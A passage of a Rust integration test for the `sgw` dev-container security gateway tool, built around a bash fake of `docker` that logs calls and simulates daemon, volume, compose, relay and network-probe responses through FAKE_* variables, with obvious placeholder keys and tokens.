//! `sgw` end to end, against a fake `docker` on PATH (#234).
//!
//! The binary is run as a process; the fake docker logs every argv it was given and what came
//! down its stdin, and answers the few queries `sgw` makes (`ps -q`, `inspect`, `port`). No
//! Docker is needed. Built only with the `host` feature, like the binary.
#![cfg(feature = "host")]

use std::path::{Path, PathBuf};
use std::process::Command;

struct Fixture {
    _tmp: tempfile::TempDir,
    project: PathBuf,
    bin: PathBuf,
    log: PathBuf,
}

/// A project directory, a fake docker that logs, and a fake `security` that knows nothing.
fn fixture() -> Fixture {
    let tmp = tempfile::tempdir().unwrap();
    let project = tmp.path().join("proj");
    std::fs::create_dir_all(project.join(".devcontainer")).unwrap();
    std::fs::write(
        project.join(".devcontainer/docker-compose.yml"),
        "services:\n  sekimore-gw:\n    image: x\n",
    )
    .unwrap();
    let bin = tmp.path().join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let log = tmp.path().join("docker.log");
    let script = format!(
        r#"#!/usr/bin/env bash
# every call: argv on one line (a script's newlines as \n), then stdin (if any) marked
EMPTY='{{"services":{{}}}}'
l=$*; printf '%s\n' "${{l//$'\n'/\\n}}" >> "{log}"
printf 'HINTS=%s\n' "${{DOCKER_CLI_HINTS:-unset}}" >> "{log}"
# #741: docker is never run from the project (a `provider:` would run ./compose from there)
[ "$PWD" = / ] || printf 'CWD=%s\n' "$PWD" >> "{log}"
# #873: a daemon that answers nothing (FAKE_DOCKER_DOWN)
[ -n "${{FAKE_DOCKER_DOWN:-}}" ] && {{ echo "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?" >&2; exit 1; }}
# #842: the gateway's restart failing (FAKE_FAIL_GW_RESTART), dev's setup failing (FAKE_FAIL_SETUP)
[ -n "${{FAKE_FAIL_GW_RESTART:-}}" ] && [ "$*" = "restart cid123" ] && exit 1
[ -n "${{FAKE_FAIL_SETUP:-}}" ] && [ "$1" = exec ] && case "$*" in *"sgw-agent setup"*) exit 1 ;; esac
# #841: docker not answering the list of every container (FAKE_PS_ALL_FAILS), or which mount a
# volume (FAKE_MOUNTS_UNANSWERED)
[ -n "${{FAKE_PS_ALL_FAILS:-}}" ] && [ "$1 $2 $3" = "ps -a --format" ] && {{ echo "Cannot connect to the Docker daemon" >&2; exit 1; }}
[ -n "${{FAKE_MOUNTS_UNANSWERED:-}}" ] && [ "$1 $2 $3" = "ps -a -q" ] && {{ echo "Cannot connect to the Docker daemon" >&2; exit 1; }}
# #780: the compose read by a real Compose (FAKE_REAL_DOCKER, the real docker): `config` needs
# no daemon, and the files are the project's and sgw's as written
[ -n "${{FAKE_REAL_DOCKER:-}}" ] && [ "$1" = compose ] && case "$*" in *" config --format json"*)
  exec "$FAKE_REAL_DOCKER" "$@" ;; esac
# #741: an image's registry digests: its own repository's, or none (FAKE_NO_DIGEST: built here)
case "$1 $2" in "image inspect")
  img="${{@: -1}}"
  # a running container's image, by id: pulled from the gateway's registry, or built here
  case "$img" in sha256:*)
    if [ -n "${{FAKE_BUILT_HERE:-}}" ]; then echo '[]'; else echo '["ghcr.io/amakata/sekimore-gw@sha256:feed"]'; fi
    exit 0 ;; esac
  # FAKE_NO_DIGEST_UNTIL_PULL: a tag built here, until a pull puts the registry's back
  if [ -n "${{FAKE_NO_DIGEST:-}}" ] || {{ [ -n "${{FAKE_NO_DIGEST_UNTIL_PULL:-}}" ] && [ ! -e "{log}.pulled" ]; }}; then echo '[]'
  else printf '["%s@sha256:feed"]\n' "${{img%:*}}"; fi
  exit 0 ;; esac
case "$1" in pull) touch "{log}.pulled" ;; esac
# 0.3.0-alpha.5: the relay's maint and ready; a gateway from before has neither (clap's 2)
case "$*" in *"sekimore-relay maint --help"*|*"sekimore-relay ready"*)
  [ -n "${{FAKE_OLD_GATEWAY:-}}" ] && exit 2; exit 0 ;; esac
# #739: an exec that hangs (FAKE_HANG names a word of it), and every exec slowed by
# FAKE_EXEC_DELAY seconds, the gateway's config and check by FAKE_GW_DELAY more
if [ "$1" = exec ] || [ "$1" = run ]; then
  [ -n "${{FAKE_HANG:-}}" ] && case "$*" in *"$FAKE_HANG"*) exec sleep 30 ;; esac
  sleep "${{FAKE_EXEC_DELAY:-0}}"
  case "$*" in *"sekimore-relay config"*|*"sekimore-relay check"*) sleep "${{FAKE_GW_DELAY:-0}}" ;; esac
fi
# #760: the relay's host key, read off its key file in the gateway
case "$*" in *" ssh-keygen -y -f /data/relay/host_key")
  echo "ssh-ed25519 AAAAC3NzaFAKEhostkey sekimore-relay host key"; exit 0 ;; esac
# #760: the gateway's Web UI asked inside the gateway (`sh -c <in-gateway GET> sh <perl> <path>`):
# its relay as /api/relay/config reports it (FAKE_RELAY_JSON replaces it; a project relaying
# github.com for o/r on 22), and its policy with FAKE_FULL: /api/config (FAKE_API_CONFIG),
# /api/proxy-env (FAKE_PROXY_ENV), /api/domains/allowed (FAKE_ALLOWED)
if [ "$1" = exec ]; then
  case "$*" in *'http 127.0.0.1 "${{SEKIMORE_WEB_PORT:-8080}}"'*)
    rj='{{"enabled":true,"api_listen":"0.0.0.0:8420","state_dir":"/data/relay","repos":[{{"name":"o/r","host":"github.com"}}],"upstreams":[{{"domain":"github.com","ssh_port":22,"default":true}}]}}'
    case "${{@: -1}}" in
      /api/relay/config) printf '%s' "${{FAKE_RELAY_JSON-$rj}}" ;;
      /api/config) ac='{{}}'; [ -n "${{FAKE_FULL:-}}" ] && printf '%s' "${{FAKE_API_CONFIG:-$ac}}" ;;
      /api/proxy-env) printf '%s' "${{FAKE_PROXY_ENV:-}}" ;;
      /api/domains/allowed) printf '%s' "${{FAKE_ALLOWED:-}}" ;;
    esac
    exit 0 ;;
  esac
fi
# #760: a file out of dev (`docker cp <cid>:<path> -`), as a tar: from FAKE_DEV_ROOT's home/ and
# env when set, else a dev that agent-setup set up (a key, a token)
if [ "$1" = cp ]; then
  p=${{2#*:}}; src=
  if [ -n "${{FAKE_DEV_ROOT:-}}" ]; then
    case $p in /etc/sekimore-agent/env) src=$FAKE_DEV_ROOT/env ;; /home/vscode/*) src=$FAKE_DEV_ROOT/home/${{p#/home/vscode/}} ;; esac
  elif [ -z "${{FAKE_NO_DEV_FILES:-}}" ]; then
    d="{log}.dev"; mkdir -p "$d"
    printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\nFAKEKEY\n-----END OPENSSH PRIVATE KEY-----\n' > "$d/id_ed25519"
    printf 'SEKIMORE_TOKEN=skm_fake\n' > "$d/env"
    case $p in /etc/sekimore-agent/env) src=$d/env ;; /home/vscode/.ssh/sekimore/id_ed25519) src=$d/id_ed25519 ;; esac
  fi
  if [ -z "$src" ] || [ ! -f "$src" ] || [ -L "$src" ]; then
    echo "Error response from daemon: Could not find the file $p in container ${{2%%:*}}" >&2; exit 1
  fi
  exec tar -cf - -C "$(dirname "$src")" "$(basename "$src")"
fi
# #741: the approvals' one-shot container: the volume it is on (FAKE_NO_VOLUME: not there), and
# `approvals list` answering FAKE_APPROVALS (else what `approvals add` kept, as the database
# would) on the volume FAKE_APPROVALS_ON (any when unset); FAKE_NO_APPROVALS: an image without
# the subcommand; FAKE_ADD_LOST: an add that keeps nothing. Its stdin is logged
# #776: a volume's labels as Docker 29 prints them (`--format '{{{{json .Labels}}}}'`): made by
# another compose project when FAKE_SHARED names it, by none (null) when FAKE_UNLABELLED does,
# not there when FAKE_GONE does; else by this stack's
# #807: `volume ls --format '{{{{.Name}}}}'`: the volumes FAKE_VOLUME_LIST names, one a line;
# FAKE_VOLUMES_UNANSWERED: a daemon that does not answer
case "$1 $2" in "volume ls")
  [ -n "${{FAKE_VOLUMES_UNANSWERED:-}}" ] && {{ echo "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?" >&2; exit 1; }}
  for v in ${{FAKE_VOLUME_LIST:-}}; do echo "$v"; done
  exit 0 ;; esac
# #841: the containers that mount a volume (`ps -a -q --filter volume=V`): one when
# FAKE_VOLUME_MOUNTED names it; `volume rm` of a volume
case "$1 $2 $3 $4" in "ps -a -q --filter")
  case " ${{FAKE_VOLUME_MOUNTED:-}} " in *" ${{5#volume=}} "*) echo mnt1 ;; esac
  exit 0 ;; esac
case "$1 $2" in "volume rm") exit 0 ;; esac
# #841: the relays dev's sgw-agent setup saved (FAKE_DEV_RELAYS; none saved when unset), or a
# file without end (FAKE_DEV_RELAYS_ENDLESS)
case "$*" in *" cat /etc/sekimore-agent/relays.json")
  [ -n "${{FAKE_DEV_RELAYS_ENDLESS:-}}" ] && exec yes '{{"relays":[]}}'
  [ -n "${{FAKE_DEV_RELAYS:-}}" ] || exit 1; printf '%s' "$FAKE_DEV_RELAYS"; exit 0 ;; esac
# #841: a plugin's container, running (FAKE_PLUGINS_RUNNING names its services), in the list of
# every container
case "$1 $2 $3" in "ps -a --format")
  for svc in ${{FAKE_PLUGINS_RUNNING:-}}; do
    printf 'pl-%s\trunning\t%s\tproj-%s-1\tUp 1 minute\t%s\n' "$svc" "${{FAKE_WD:-{wd}}}" "$svc" "$svc"
  done ;; esac
# #899: `volume create` (its argv logged above): the volume is there from then on, labelled with
# the project it was given; FAKE_CREATE_FAIL: docker refuses; FAKE_CREATE_RACE: another made it
# between sgw's look and its create (docker then answers for that one, as it does)
case "$1 $2" in "volume create")
  v="${{@: -1}}"
  [ -n "${{FAKE_CREATE_FAIL:-}}" ] && {{ echo "Error response from daemon: create $v: permission denied" >&2; exit 1; }}
  pj=; prev=
  for a in "$@"; do [ "$prev" = --label ] && case "$a" in com.docker.compose.project=*) pj=${{a#*=}} ;; esac; prev=$a; done
  [ -n "${{FAKE_CREATE_RACE:-}}" ] && pj=other_devcontainer
  printf '%s' "$pj" > "{log}.vol-$v"; echo "$v"; exit 0 ;; esac
case "$1 $2 $4" in "volume inspect {{{{json .Labels}}}}")
  [ -e "{log}.vol-$5" ] && {{ printf '{{"com.docker.compose.project":"%s","com.docker.compose.volume":"gateway-data"}}\n' "$(cat "{log}.vol-$5")"; exit 0; }} ;; esac
case "$1 $2 $4" in "volume inspect {{{{json .Labels}}}}")
  v="$5"
  # no volume at all unless the containers mount some (FAKE_MOUNTS) or FAKE_VOLUMES_EXIST says so
  [ -n "${{FAKE_MOUNTS:-}}${{FAKE_VOLUMES_EXIST:-}}" ] || {{ echo "Error response from daemon: get $v: no such volume" >&2; exit 1; }}
  case " ${{FAKE_GONE:-}} " in *" $v "*) echo "Error response from daemon: get $v: no such volume" >&2; exit 1 ;; esac
  case " ${{FAKE_UNLABELLED:-}} " in *" $v "*) echo null; exit 0 ;; esac
  p=proj_devcontainer
  case " ${{FAKE_SHARED:-}} " in *" $v "*) p=${{FAKE_SHARED_OWNER:-other_devcontainer}} ;; esac
  printf '{{"com.docker.compose.project":"%s","com.docker.compose.version":"2.30.0","com.docker.compose.volume":"x"}}\n' "$p"
  exit 0 ;; esac
# FAKE_VOLUME_UNANSWERED: a daemon that does not answer for the volume
case "$1 $2" in "volume inspect")
  [ -n "${{FAKE_VOLUME_UNANSWERED:-}}" ] && {{ echo "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?" >&2; exit 1; }}
  # FAKE_VOLUME_APPEARS: not there at the first look, then there, made by another project
  [ -n "${{FAKE_NO_VOLUME:-}}" ] && [ ! -e "{log}.vol-$5" ] && {{
    [ -n "${{FAKE_VOLUME_APPEARS:-}}" ] && printf other_devcontainer > "{log}.vol-$5"
    echo "Error response from daemon: get $5: no such volume" >&2; exit 1; }}; echo "$5"; exit 0 ;; esac
if [ "$1" = run ]; then case "$*" in *" approvals "*)
  case "$*" in *" -i "*) {{ cat; echo; }} | sed 's/^/STDIN: /' >> "{log}" ;; esac
  [ -n "${{FAKE_NO_APPROVALS:-}}" ] && {{ echo "error: unrecognized subcommand 'approvals'" >&2; exit 2; }}
  case "$*" in
    *" approvals list "*)
      on=${{FAKE_APPROVALS_ON:-}}
      if [ -z "$on" ] || case "$*" in *" -v $on:/data "*) true ;; *) false ;; esac; then
        if [ -n "${{FAKE_APPROVALS:-}}" ]; then printf '%s\n' "$FAKE_APPROVALS"
        elif [ -e "{log}.approved" ]; then printf '[%s]\n' "$(paste -sd, "{log}.approved")"
        else echo '[]'; fi
      else echo '[]'; fi ;;
    *" approvals add "*) [ -n "${{FAKE_ADD_FAIL:-}}" ] && {{ echo "disk full" >&2; exit 1; }}
      h=; m=; prev=; for a in "$@"; do case $prev in --hash) h=$a ;; --mac) m=$a ;; esac; prev=$a; done
      [ -n "${{FAKE_ADD_LOST:-}}" ] || printf '{{"hash":"%s","mac":"%s"}}\n' "$h" "$m" >> "{log}.approved"
      echo approved ;;
  esac
  exit 0 ;;
esac; fi
# #793: the configurations' one-shot container: the real relay (FAKE_RELAY) on a database of the
# fixture's ({log}.db, the audit log beside it); FAKE_NO_CONFIG_APPROVALS: an image without it
if [ "$1" = run ]; then case "$*" in *" config-approvals "*)
  [ -n "${{FAKE_NO_CONFIG_APPROVALS:-}}" ] && {{ echo "error: unrecognized subcommand 'config-approvals'" >&2; exit 2; }}
  a=(); seen=
  for x in "$@"; do
    if [ -n "$seen" ]; then
      case "$x" in /data/security_gateway.db) x="{log}.db" ;; /data/relay/audit.jsonl) x="{log}.audit/audit.jsonl" ;; esac
      a+=("$x")
    elif [ "$x" = config-approvals ]; then seen=1; fi
  done
  exec "$FAKE_RELAY" config-approvals "${{a[@]}}" ;;
esac; fi
# #760: a probe container in dev's network (`docker run … sh -c <script> sh <args>`). Its stdin
# is logged. With FAKE_FULL the network behaves: the relay answers at the gateway's address
# (172.18.0.2) on the port the gateway reports, for the host key it holds and dev's key and
# token (on stdin); anything else is refused. The route, egress and ping probes say
# FAKE_ROUTE, FAKE_EGRESS and FAKE_ICMP (blocked, blocked, silent). Without FAKE_FULL a probe
# says nothing and exits 0. FAKE_RUN_125 names a word of a probe Docker cannot start
if [ "$1" = run ]; then
  in=$(cat); printf 'RUNSTDIN: %s\n' "${{in//$'\n'/\\n}}" >> "{log}"
  [ -n "${{FAKE_RUN_125:-}}" ] && case "$*" in *"$FAKE_RUN_125"*)
    echo "docker: Error response from daemon: No such image: sha256:abc." >&2; exit 125 ;; esac
  a=("$@"); s=; r=()
  for ((i = 1; i < ${{#a[@]}}; i++)); do
    if [ "${{a[$i]}}" = -c ] && [ "${{a[$((i-1))]}}" = /bin/sh ]; then s=${{a[$((i+1))]}}; r=("${{a[@]:$((i+3))}}"); break; fi
  done
  [ -n "${{FAKE_FULL:-}}" ] || exit 0
  key='-----BEGIN OPENSSH PRIVATE KEY-----'
  case $s in
    *git-upload-pack*)
      if [ "${{r[0]}} ${{r[1]}} ${{r[2]}}" = "sekimore-relay ssh-ed25519 AAAAC3NzaFAKEhostkey 172.18.0.2 22" ] && case $in in "$key"*) true ;; *) false ;; esac; then
        [ "${{r[3]}}" = o/r ] && {{ printf '000dabc HEAD\n0000'; exit 0; }}
        echo "ERROR: repository \"${{r[3]}}\" is not in project \"p\"" >&2; exit 1
      fi
      echo "Host key verification failed." >&2; exit 255 ;;
    *"exec sgw-agent"*)
      case " $* " in *" SEKIMORE_ENDPOINT=http://172.18.0.2:8420 "*) ;; *)
        echo "sgw-agent: cannot reach the gateway" >&2; exit 1 ;; esac
      [ "${{in%%$'\n'*}}" = skm_fake ] || {{ echo "sgw-agent: unknown token" >&2; exit 1; }}
      [ "${{r[0]}}" = whoami ] && echo "permissions: pr:read"; exit 0 ;;
    *"s_client -quiet"*)
      [ "${{r[*]}}" = "172.18.0.2 443 api.github.com" ] && {{ printf 'HTTP/1.1 200 OK\r\nServer: x\r\n\r\n{{}}'; exit 0; }}
      echo "connect: Connection refused" >&2; exit 1 ;;
    *" http "*) [ "${{r[1]}} ${{r[2]}}" = "172.18.0.2 8080" ] || exit 7; exit 0 ;;
    *" icmp "*) echo "${{FAKE_ICMP-silent}}"; exit 0 ;;
    *"ip route replace"*) echo "${{FAKE_ROUTE-blocked}}"; exit 0 ;;
    *' dns "$2"'*)
      # FAKE_EGRESS for each name, or `relayed:<name>` for names the gateway relays
      case " ${{FAKE_RELAYED:-}} " in *" ${{r[2]}} "*) echo relayed; exit 0 ;; esac
      echo "${{FAKE_EGRESS-blocked}}"; exit 0 ;;
  esac
  exit 0
fi
# #739: a gateway with a 443 target and a built-in sidecar, a project that may read pull
# requests, and the bridge's address: what verify's later items read off the earlier ones
if [ -n "${{FAKE_FULL:-}}" ]; then
  case "$*" in
    *"sekimore-relay config"*) echo "  443 target: api.github.com (passthrough)"; exit 0 ;;
    *"sekimore-relay check"*) echo "  sidecar jira: ok — signed in"; exit 0 ;;
  esac
  case "$1 $2" in "network inspect") echo 172.18.0.1; exit 0 ;; esac
fi
# #752: dev's PATH starts with mise's shims, as the image's does, and the agent can write
# there. A dev exec's wrapper and env prefix are run for real to find the PATH its command gets;
# one that would find the shims is logged. dev's static scripts (the batch) set their own PATH,
# and #760 took the network probes out of dev
if [ -n "${{FAKE_SHIMS:-}}" ] && [ "$1 $3 $4" = "exec -u vscode" ]; then
  case "$*" in *"od -An -tx1"*) ;; *)
    a=("$@"); set -- "${{a[@]:9}}"; pre=()
    if [ "$1" = /usr/bin/env ]; then
      pre=("$1"); shift
      while case "$1" in *=*) true ;; *) false ;; esac; do pre+=("$1"); shift; done
    fi
    p=$(PATH="$FAKE_SHIMS:/usr/bin:/bin" /bin/sh -c "${{a[7]}}" "${{a[8]}}" "${{pre[@]}}" /bin/sh -c 'printf %s "$PATH"')
    case ":$p:" in *":$FAKE_SHIMS:"*)
      echo "SHIMMED: $*" >> "{log}"
    esac
    set -- "${{a[@]}}" ;;
  esac
fi
# #756: dev's git config under FAKE_GIT_HOME (home/ and the env file env): `sgw signing-key`'s
# script and verify's signing probe run for real there
if [ -n "${{FAKE_GIT_HOME:-}}" ] && [ "$1 $3 $4" = "exec -u vscode" ]; then
  case "$*" in *"od -An -tx1"*) ;; *"user.signingkey"*)
    exec env -u SEKIMORE_SIGNING_SOCK HOME="$FAKE_GIT_HOME/home" GIT_CONFIG_NOSYSTEM=1 /bin/sh -c "${{@: -1}}" ;; esac
fi
# #739: verify's dev-side scripts in one exec: each answered between the runner's markers,
# dev's version as below and the rest with nothing
case "$*" in *"od -An -tx1"*)
  while [ $# -gt 0 ]; do case "$1" in *"od -An -tx1"*) shift 2; break ;; esac; shift; done
  n=0
  for s do
    o=; c=0; case "$s" in "sekimore-relay --version") o="sekimore-relay ${{FAKE_DEV_VERSION:-0.3.0-alpha.8}}\n" ;; esac
    # #756: the signing probe, for real against FAKE_GIT_HOME
    case "$s" in *"commit.gpgsign"*) [ -n "${{FAKE_GIT_HOME:-}}" ] && \
      o="$(env -u SEKIMORE_SIGNING_SOCK HOME="$FAKE_GIT_HOME/home" GIT_CONFIG_NOSYSTEM=1 /bin/sh -c "${{s//\/etc\/sekimore-agent\/env/$FAKE_GIT_HOME/env}}")\n" ;; esac
    # an agent socket that said one key, then hung until the script's limit
    [ "$n" = 0 ] && [ -n "${{FAKE_AGENTS_HUNG:-}}" ] && {{ o="env 1\n"; c=124; }}
    printf '%s %s\n' "$n" "$(printf "$o\n$c" | od -An -tx1 -v | tr -d ' \n')"
    n=$((n+1))
  done; exit 0 ;; esac
# #521: each part's own version; dev is exec'd as vscode
case "$*" in *"-u vscode cid123 sekimore-relay --version"*) echo "sekimore-relay ${{FAKE_DEV_VERSION:-0.3.0-alpha.8}}"; exit 0 ;;
  *"sekimore-relay --version"*) echo "sekimore-relay ${{FAKE_GW_VERSION:-0.3.0-alpha.8}}"; exit 0 ;; esac
# #362: the store's state word, for the unlock step
case "$*" in *"sekimore-relay store-status"*) echo "${{FAKE_STORE:-unlocked}}"; exit 0 ;; esac
# #480: the gateway's config.yml, and the services the compose declares
case "$*" in *SEKIMORE_CONFIG_PATH*) printf '%b' "${{FAKE_CONFIG:-}}"; exit 0 ;; esac
case "$*" in *"config --format json"*|*"config --services"*)
  [ -n "${{FAKE_COMPOSE_FAIL:-}}" ] && {{ echo "no configuration file provided: not found" >&2; exit 1; }} ;; esac
case "$*" in *"config --services"*) printf '%b' "${{FAKE_SERVICES:-}}"; exit 0 ;; esac
# #741: the unsafe settings: sgw's own files (.sgw-baseline.*) are FAKE_BASELINE_JSON, the
# files update --apply is about to write (.sgw-next.*) and the stack's are FAKE_COMPOSE_JSON;
# both default to the same empty compose, which holds nothing unsafe
# #741: the env file sgw's own files are read with, as it was (it is gone afterwards)
case "$*" in *"/.sgw-baseline.env "*)
  prev=; for a in "$@"; do [ "$prev" = --env-file ] && printf 'BASEENV: %s\n' "$(tr '\n' ' ' < "$a")" >> "{log}"; prev=$a; done ;; esac
# #741: the env files, unresolved (FAKE_UNRESOLVED_JSON), and the services' config hashes
# (FAKE_CONFIG_HASHES) against the running containers' (FAKE_RUNNING_HASHES, `service\thash`);
# the output's form is from memory of Compose, not read off a real one
# a file only a running container was made with (dev-extra.yml): FAKE_COMPOSE_JSON_EXTRA; the
# read with no variable put in: FAKE_RAW_JSON
# Dev Containers' overlays read for the settings: FAKE_COMPOSE_JSON_OVERLAY
case "$*" in *"docker-compose.devcontainer."*"config --format json"*)
  [ -n "${{FAKE_COMPOSE_JSON_OVERLAY:-}}" ] && {{ printf '%b' "$FAKE_COMPOSE_JSON_OVERLAY"; exit 0; }} ;; esac
case "$*" in *"/dev-extra.yml "*"config --format json"*)
  [ -n "${{FAKE_COMPOSE_JSON_EXTRA:-}}" ] && {{ printf '%b' "$FAKE_COMPOSE_JSON_EXTRA"; exit 0; }} ;; esac
case "$*" in *"config --format json --no-interpolate"*)
  [ -n "${{FAKE_RAW_JSON:-}}" ] && {{ printf '%b' "$FAKE_RAW_JSON"; exit 0; }} ;; esac
case "$*" in *"config --format json --no-env-resolution"*)
  [ -n "${{FAKE_UNRESOLVED_JSON:-}}" ] && {{ printf '%b' "$FAKE_UNRESOLVED_JSON"; exit 0; }} ;; esac
# a container's own files (its labels): one with override.yml among them is answered by
# FAKE_CONFIG_HASHES_OVERRIDE; one with gone.yml among them cannot be read
case "$*" in *"config --hash"*)
  case "$*" in *"/gone.yml "*) echo "open gone.yml: no such file or directory" >&2; exit 1 ;; esac
  case "$*" in *"/override.yml "*) printf '%b' "${{FAKE_CONFIG_HASHES_OVERRIDE:-}}"; exit 0 ;; esac
  printf '%b' "${{FAKE_CONFIG_HASHES:-}}"; exit 0 ;; esac
# the running containers' services and ids: FAKE_RUNNING_IMAGES (`service\tid`)
case "$1 $2 $*" in "ps --filter"*'service"}}}}'?'{{{{.ID}}}}') printf '%b' "${{FAKE_RUNNING_IMAGES:-}}"; exit 0 ;; esac
# FAKE_RUNNING_HASHES_LATER: what runs once the gateway was recreated or restarted
case "$1 $2" in "ps --filter")
  if [ -e "{log}.acted" ] && [ -n "${{FAKE_RUNNING_HASHES_LATER:-}}" ]; then printf '%b' "$FAKE_RUNNING_HASHES_LATER"; exit 0; fi
  printf '%b' "${{FAKE_RUNNING_HASHES:-}}"; exit 0 ;; esac
case "$*" in *"/.sgw-baseline."*"config --format json"*)
  printf '%b' "${{FAKE_BASELINE_JSON:-${{FAKE_COMPOSE_JSON:-$EMPTY}}}}"; exit 0 ;; esac
case "$*" in *"/.sgw-next."*"config --format json"*)
  printf '%b' "${{FAKE_COMPOSE_JSON:-$EMPTY}}"; exit 0 ;; esac
# #741: `sgw update --migrate --apply` compares the files it would write (in a directory
# sgw-migrate-* of the host's) with the project's own; FAKE_COMPOSE_JSON_AFTER is what compose
# says of the first
# #874: FAKE_COMPOSE_JSON_WRITTEN is what it says of the files it would write
case "$*" in *"/sgw-migrate-"*"/written-"*"config --format json"*)
  if [ -n "${{FAKE_COMPOSE_JSON_WRITTEN:-}}" ]; then printf '%b' "$FAKE_COMPOSE_JSON_WRITTEN"; exit 0; fi ;; esac
case "$*" in *"/sgw-migrate-"*"config --format json"*)
  printf '%b' "${{FAKE_COMPOSE_JSON_AFTER:-${{FAKE_COMPOSE_JSON:-}}}}"; exit 0 ;; esac
# #731: the compose as JSON; a sidecar's restart that fails
# #741: FAKE_COMPOSE_JSON_LATER is the stack's compose once the gateway was recreated or restarted
case "$*" in *" up -d --force-recreate --remove-orphans "*|"restart cid123") touch "{log}.acted" ;; esac
# #793: the gateway's start writes what it runs from its database ({log}.state), as its
# entrypoint does; and what it runs is read off that state file
case "$*" in *" up -d --force-recreate --remove-orphans "*|"restart cid123")
  [ -z "${{FAKE_NO_CONFIG_APPROVALS:-}}" ] && "$FAKE_RELAY" config-approvals materialize --db "{log}.db" --out "{log}.eff" --state "{log}.state" >/dev/null 2>&1 ;; esac
case "$*" in *"cat /var/lib/sekimore/config.state.json")
  [ -e "{log}.state" ] || exit 1; exec cat "{log}.state" ;; esac
case "$*" in *"config --format json"*)
  if [ -e "{log}.acted" ] && [ -n "${{FAKE_COMPOSE_JSON_LATER:-}}" ]; then printf '%b' "$FAKE_COMPOSE_JSON_LATER"; exit 0; fi ;; esac
case "$*" in *"config --format json"*) printf '%b' "${{FAKE_COMPOSE_JSON:-$EMPTY}}"; exit 0 ;; esac
case "$*" in *"config --images sekimore-gw"*) printf '%b' "${{FAKE_DECLARED_IMAGE:-}}"; exit 0 ;; esac
case "$1 $2" in "restart sc-"*|"restart sn-"*) case " ${{FAKE_FAIL_RESTART:-}} " in *" ${{2#s?-}} "*) exit 1 ;; esac ;; esac
# the sidecars' up: fails when told to, else the sidecars get new containers (sn- for sc-)
case "$*" in *" up -d --force-recreate --no-deps "*)
  [ -n "${{FAKE_FAIL_SIDECAR_UP:-}}" ] && exit 1; touch "{log}.gen" ;; esac
# #806: the compose projects of the containers that mount a volume (`ps -a --filter volume=V`):
# this stack's, and FAKE_USERS' `volume=project` pairs
# FAKE_USERS_FAIL: docker cannot answer
case "$1 $2 $3" in "ps -a --filter") case "$4" in volume=*)
  [ -n "${{FAKE_USERS_FAIL:-}}" ] && {{ echo "Cannot connect to the Docker daemon" >&2; exit 1; }}
  v=${{4#volume=}}; echo proj_devcontainer
  for u in ${{FAKE_USERS:-}}; do [ "${{u%%=*}}" = "$v" ] && echo "${{u#*=}}"; done
  exit 0 ;; esac ;; esac
case "$1 $2" in
  "ps -q") echo cid123 ;;
  "ps -a")
    # find_container: this stack's gateway, and another project's running beside it
    svc="${{4#label=com.docker.compose.service=}}"
    if [ "$5" = "--format" ] && [ -n "${{FAKE_PER_SERVICE:-}}" ] && [ "$svc" != sekimore-gw ] && [ "$svc" != dev ]; then
      # #731: each sidecar its own container (a new one after the sidecars' up, unless
      # FAKE_STALE names it), stopped when FAKE_DOWN names it
      p=sc; [ -e "{log}.gen" ] && case " ${{FAKE_STALE:-}} " in *" $svc "*) ;; *) p=sn ;; esac
      case " ${{FAKE_DOWN:-}} " in
        *" $svc "*) printf '%s-%s\texited\t%s\tproj-%s-1\tExited (1) 2 seconds ago\n' "$p" "$svc" "{wd}" "$svc" ;;
        *) printf '%s-%s\trunning\t%s\tproj-%s-1\tUp 1 second\n' "$p" "$svc" "{wd}" "$svc" ;;
      esac
      # a second replica when FAKE_REPLICAS names it
      case " ${{FAKE_REPLICAS:-}} " in *" $svc "*)
        printf '%s-%s\trunning\t%s\tproj-%s-2\tUp 1 second\n' "r$p" "$svc" "{wd}" "$svc" ;; esac
    elif [ "$3" = "--format" ]; then
      # #739: every container at once, the service in the sixth column (verify)
      printf 'other9\trunning\t/elsewhere/.devcontainer\tother-sekimore-gw-1\tUp 3 days\tsekimore-gw\n'
      # #873: no dev container (FAKE_NO_DEV), or dev's containers as FAKE_DEV_ROWS says
      # (`id:state` each); another project's dev is always there
      printf 'otherdev\trunning\t/elsewhere/.devcontainer\tother-dev-1\tUp 3 days\tdev\n'
      for svc in sekimore-gw dev sekimore-github; do
        [ "$svc" = dev ] && [ -n "${{FAKE_NO_DEV:-}}" ] && continue
        if [ "$svc" = dev ] && [ -n "${{FAKE_DEV_ROWS:-}}" ]; then
          for r in $FAKE_DEV_ROWS; do
            printf '%s\t%s\t%s\tproj-dev-%s\tExited (0)\tdev\n' "${{r%%:*}}" "${{r#*:}}" "${{FAKE_WD:-{wd}}}" "${{r%%:*}}"
          done
          continue
        fi
        printf 'cid123\trunning\t%s\tproj-%s-1\tUp 2 hours\t%s\n' "${{FAKE_WD:-{wd}}}" "$svc" "$svc"
      done
    elif [ "$5" = "--format" ]; then
      printf 'other9\trunning\t/elsewhere/.devcontainer\tother-sekimore-gw-1\tUp 3 days\n'
      [ "$svc" = dev ] && [ -n "${{FAKE_NO_DEV:-}}" ] && exit 0
      if [ "$svc" = dev ]; then
        printf 'otherdev\trunning\t/elsewhere/.devcontainer\tother-dev-1\tUp 3 days\n'
        if [ -n "${{FAKE_DEV_ROWS:-}}" ]; then
          for r in $FAKE_DEV_ROWS; do
            printf '%s\t%s\t%s\tproj-dev-%s\tExited (0)\n' "${{r%%:*}}" "${{r#*:}}" "${{FAKE_WD:-{wd}}}" "${{r%%:*}}"
          done
          exit 0
        fi
      fi
      printf 'cid123\trunning\t%s\tproj-sekimore-gw-1\tUp 2 hours\n' "${{FAKE_WD:-{wd}}}"
    elif [ "$3" = "-q" ]; then [ -n "${{FAKE_EMPTY_STACK:-}}" ] || echo cid123
    else echo "  proj-sekimore-gw-1  Up 2 hours  (ghcr.io/amakata/sekimore-gw:0.2.46)"; fi ;;
  "inspect -f")
    case "$3" in
      *working_dir*) echo "{wd}" ;;
      *config_files*) echo "${{FAKE_CONFIG_FILES:-docker-compose.yml,docker-compose.relay.yml}}" ;;
      *environment_file*) echo "" ;;
      *"compose.project\""*) echo "proj_devcontainer" ;;
      "{{{{.Config.Image}}}}") echo "ghcr.io/amakata/sekimore-gw:0.2.46" ;;
      "{{{{.Image}}}}") echo "sha256:abc" ;;
